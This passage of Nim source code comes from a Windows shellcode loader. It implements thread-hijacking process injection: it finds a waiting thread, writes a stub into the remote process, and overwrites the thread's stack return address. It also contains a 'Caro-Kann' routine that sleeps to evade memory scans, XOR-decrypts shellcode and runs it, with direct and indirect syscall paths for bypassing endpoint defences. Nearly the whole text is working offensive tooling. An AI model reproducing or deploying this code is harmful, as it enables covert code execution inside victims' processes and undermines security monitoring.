        if procInfo.NextEntryOffset == 0:
          break
        procInfo = cast[ptr SYSTEM_PROCESS_INFORMATION](
          cast[int](procInfo) + procInfo.NextEntryOffset.int
        )

      if not found:
        when defined(VERBOSE):
          echo &"[!] Process {pid} not found"
        dealloc(buffer)
        CloseHandle(hProcess)
        return false

      when defined(VERBOSE):
        echo &"[+] Found target process with {procInfo.NumberOfThreads} threads"

      # STEP 9: Find suitable WrQueue thread
      let threadCount = procInfo.NumberOfThreads
      let threadsPtr = addr procInfo.Threads[0]
      var suitableRsp: ULONGLONG = 0
      var originalReturn: ULONGLONG = 0
      var targetTid: DWORD = 0

      for i in 0..<threadCount:
        let threadInfo = cast[ptr SYSTEM_THREAD_INFORMATION](
          cast[int](threadsPtr) + i * sizeof(SYSTEM_THREAD_INFORMATION)
        )
        let tid = cast[DWORD](threadInfo.ClientId.UniqueThread)

        if threadInfo.ThreadState == Waiting and threadInfo.WaitReason == WrQueue:
          when defined(VERBOSE):
            echo &"[*] Found WrQueue thread TID {tid}"

          var hThread: HANDLE = 0
          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            var clientId: CLIENT_ID
            clientId.UniqueProcess = 0
            clientId.UniqueThread = cast[HANDLE](tid)

            var oa2: OBJECT_ATTRIBUTES
            oa2.Length = cast[ULONG](sizeof(OBJECT_ATTRIBUTES))
            oa2.RootDirectory = 0
            oa2.ObjectName = nil
            oa2.Attributes = 0
            oa2.SecurityDescriptor = nil
            oa2.SecurityQualityOfService = nil

            let openStatus = NtOpenThread(addr hThread, THREAD_GET_CONTEXT or THREAD_QUERY_INFORMATION, addr oa2, addr clientId)
            if openStatus != 0:
              continue
          else:
            hThread = OpenThread(THREAD_GET_CONTEXT or THREAD_QUERY_INFORMATION, WINBOOL(FALSE), tid)
            if hThread == 0:
              continue

          var ctx: CONTEXT
          ctx.ContextFlags = CONTEXT_INTEGER or CONTEXT_CONTROL

          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            let ctxStatus = NtGetContextThread(hThread, addr ctx)
            CloseHandle(hThread)
            if ctxStatus != 0:
              continue
          else:
            if GetThreadContext(hThread, addr ctx) == 0:
              CloseHandle(hThread)
              continue
            CloseHandle(hThread)

          # Read return address from stack
          var retAddr: ULONGLONG = 0
          var bytesRead: SIZE_T = 0

          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            let readStatus = NtReadVirtualMemory(
              hProcess,
              cast[PVOID](ctx.Rsp),
              addr retAddr,
              cast[SIZE_T](sizeof(ULONGLONG)),
              addr bytesRead
            )
            if readStatus != 0 or bytesRead != sizeof(ULONGLONG):
              continue
          else:
            if ReadProcessMemory(
              hProcess,
              cast[LPVOID](ctx.Rsp),
              addr retAddr,
              sizeof(ULONGLONG),
              addr bytesRead
            ) == 0 or bytesRead != sizeof(ULONGLONG):
              continue

          if not checkReturnTarget(retAddr):
            continue

          suitableRsp = ctx.Rsp
          originalReturn = retAddr
          targetTid = tid

          when defined(VERBOSE):
            echo &"[+] Selected thread TID {tid}, RSP: {ctx.Rsp:#x}, Return: {retAddr:#x}"
          break

      dealloc(buffer)

      if suitableRsp == 0:
        when defined(VERBOSE):
          echo "[!] No suitable WrQueue thread found"
        CloseHandle(hProcess)
        return false

      # STEP 10: Allocate memory for full WTH+Caro payload
      var stubAddr: PVOID = nil
      var stubSize: SIZE_T = cast[SIZE_T](fullPayload.len)

      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        status = NtAllocateVirtualMemory(
          hProcess,
          addr stubAddr,
          0,
          addr stubSize,
          MEM_COMMIT or MEM_RESERVE,
          PAGE_READWRITE
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtAllocateVirtualMemory failed for stub: {status:#x}"
          CloseHandle(hProcess)
          return false
      else:
        stubAddr = VirtualAllocEx(
          hProcess,
          nil,
          cast[SIZE_T](fullPayload.len),
          MEM_COMMIT or MEM_RESERVE,
          PAGE_READWRITE
        )
        if stubAddr == nil:
          when defined(VERBOSE):
            echo "[!] VirtualAllocEx failed for WTH stub"
          CloseHandle(hProcess)
          return false

      when defined(VERBOSE):
        echo &"[+] Allocated {fullPayload.len} bytes at {cast[ULONGLONG](stubAddr):#x} (WTH+Caro stub)"

      # STEP 10.5: Patch JMP wrapper address if using CoE wrapper
      when USE_COE_WRAPPER:
        # Caro stub is at offset 22 in fullPayload, so remote addr is stubAddr + 22
        let caroStubRemoteAddr = cast[uint64](stubAddr) + 22
        copyMem(addr fullPayload[10], unsafeAddr caroStubRemoteAddr, 8)
        when defined(VERBOSE):
          echo &"[*] Patched JMP wrapper to target Caro stub at: {caroStubRemoteAddr:#x}"

      # STEP 11: Write full WTH+Caro payload
      bytesWritten = 0

      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        status = NtWriteVirtualMemory(
          hProcess,
          stubAddr,
          unsafeAddr fullPayload[0],
          cast[SIZE_T](fullPayload.len),
          addr bytesWritten
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtWriteVirtualMemory failed for stub: {status:#x}"
          CloseHandle(hProcess)
          return false
      else:
        if WriteProcessMemory(
          hProcess,
          stubAddr,
          unsafeAddr fullPayload[0],
          cast[SIZE_T](fullPayload.len),
          addr bytesWritten
        ) == 0:
          when defined(VERBOSE):
            echo "[!] WriteProcessMemory failed for stub"
          CloseHandle(hProcess)
          return false

      when defined(VERBOSE):
        echo &"[+] Wrote {bytesWritten} bytes of WTH+Caro stub"

      # STEP 12: Write original return address at offset 0
      bytesWritten = 0

      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        status = NtWriteVirtualMemory(
          hProcess,
          stubAddr,
          addr originalReturn,
          sizeof(ULONGLONG),
          addr bytesWritten
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] Failed to write original return: {status:#x}"
          CloseHandle(hProcess)
          return false
      else:
        if WriteProcessMemory(
          hProcess,
          stubAddr,
          addr originalReturn,
          sizeof(ULONGLONG),
          addr bytesWritten
        ) == 0:
          when defined(VERBOSE):
            echo "[!] Failed to write original return"
          CloseHandle(hProcess)
          return false

      when defined(VERBOSE):
        echo &"[+] Wrote original return address ({originalReturn:#x})"

      # STEP 13: Change stub protection to RX
      var oldProtect: ULONG = 0
      var protectAddr: PVOID = stubAddr
      var protectSize: SIZE_T = cast[SIZE_T](fullPayload.len)

      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        status = NtProtectVirtualMemory(
          hProcess,
          addr protectAddr,
          addr protectSize,
          PAGE_EXECUTE_READ,
          addr oldProtect
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtProtectVirtualMemory failed: {status:#x}"
          CloseHandle(hProcess)
          return false
      else:
        if VirtualProtectEx(
          hProcess,
          stubAddr,
          cast[SIZE_T](fullPayload.len),
          PAGE_EXECUTE_READ,
          addr oldProtect
        ) == 0:
          when defined(VERBOSE):
            echo "[!] VirtualProtectEx failed"
          CloseHandle(hProcess)
          return false

      when defined(VERBOSE):
        echo "[+] Changed stub protection to RX"

      # STEP 14: Hijack thread - overwrite stack return to point to WTH stub+8
      let stubEntry = cast[ULONGLONG](stubAddr) + 8  # Skip 8-byte return placeholder
      bytesWritten = 0

      when defined(VERBOSE):
        echo &"[*] Hijacking thread {targetTid}: overwriting RSP {suitableRsp:#x} with {stubEntry:#x}"

      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        status = NtWriteVirtualMemory(
          hProcess,
          cast[PVOID](suitableRsp),
          addr stubEntry,
          sizeof(ULONGLONG),
          addr bytesWritten
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] Failed to overwrite return address: {status:#x}"
          CloseHandle(hProcess)
          return false
      else:
        if WriteProcessMemory(
          hProcess,
          cast[LPVOID](suitableRsp),
          addr stubEntry,
          sizeof(ULONGLONG),
          addr bytesWritten
        ) == 0:
          when defined(VERBOSE):
            echo "[!] Failed to overwrite return address"
          CloseHandle(hProcess)
          return false

      CloseHandle(hProcess)

      when defined(VERBOSE):
        echo "[+] WTH + Caro-Kann XOR2 injection successful!"
        echo &"[*] Thread {targetTid} will execute when it wakes up:"
        echo &"[*]   1. WTH stub preserves registers"
        echo &"[*]   2. Caro-Kann stub sleeps {sleepMs}ms"
        echo &"[*]   3. Decrypts shellcode with XOR key {xorKey:#x}"
        echo &"[*]   4. Executes decrypted shellcode"
        echo &"[*]   5. WTH stub restores registers and returns"

      return true

#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  when USE_CARO_KANN:
    # Simplified Caro-Kann: Instead of extracting a decryptor stub,
    # we use delayed decryption with a wrapper thread proc

    type CaroKannContext = object
      encryptedAddr: PVOID
      size: SIZE_T
      xorKey: uint32
      sleepTime: DWORD

    proc caroKannThreadProc(param: PVOID): DWORD {.stdcall.} =
      # This is our "clean" wrapper that kernel scans will see
      # The real encrypted payload is stored separately in RW memory

      let ctx = cast[ptr CaroKannContext](param)

      when defined(VERBOSE):
        echo &"[*] Caro-Kann: Sleeping {ctx.sleepTime}ms to avoid scan..."

      # Sleep to let memory scan pass
      Sleep(ctx.sleepTime)

      when defined(VERBOSE):
        echo "[*] Caro-Kann: Decrypting payload..."

      # XOR decrypt in-place
      let payloadBytes = cast[ptr UncheckedArray[byte]](ctx.encryptedAddr)
      for i in 0..<ctx.size:
        payloadBytes[i] = payloadBytes[i] xor byte((ctx.xorKey shr ((i mod 4) * 8)) and 0xFF)

      when defined(VERBOSE):
        echo "[*] Caro-Kann: Changing memory protection to RX..."

      # Change memory protection to RX
      var oldProtect: ULONG
      var protectAddr: PVOID = ctx.encryptedAddr
      var protectSize: SIZE_T = ctx.size

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        let status = NtProtectVirtualMemory(
          cast[HANDLE](-1),
          addr protectAddr,
          addr protectSize,
          PAGE_EXECUTE_READ,
          addr oldProtect
        )
        when defined(VERBOSE):
          if status != 0:
            echo &"[!] NtProtectVirtualMemory failed: {status:#x}"
          else:
            echo "[+] Memory protection changed to RX"
      else:
        if VirtualProtect(protectAddr, protectSize, PAGE_EXECUTE_READ, addr oldProtect) == 0:
          when defined(VERBOSE):
            echo "[!] VirtualProtect failed"
          return 1

      when defined(VERBOSE):
        echo "[*] Caro-Kann: Executing decrypted payload..."

      # Jump to decrypted payload
      let shellcodeProc = cast[proc() {.cdecl.}](ctx.encryptedAddr)
      shellcodeProc()

      return 0

#═══════════════════════════════════════════════════════════════
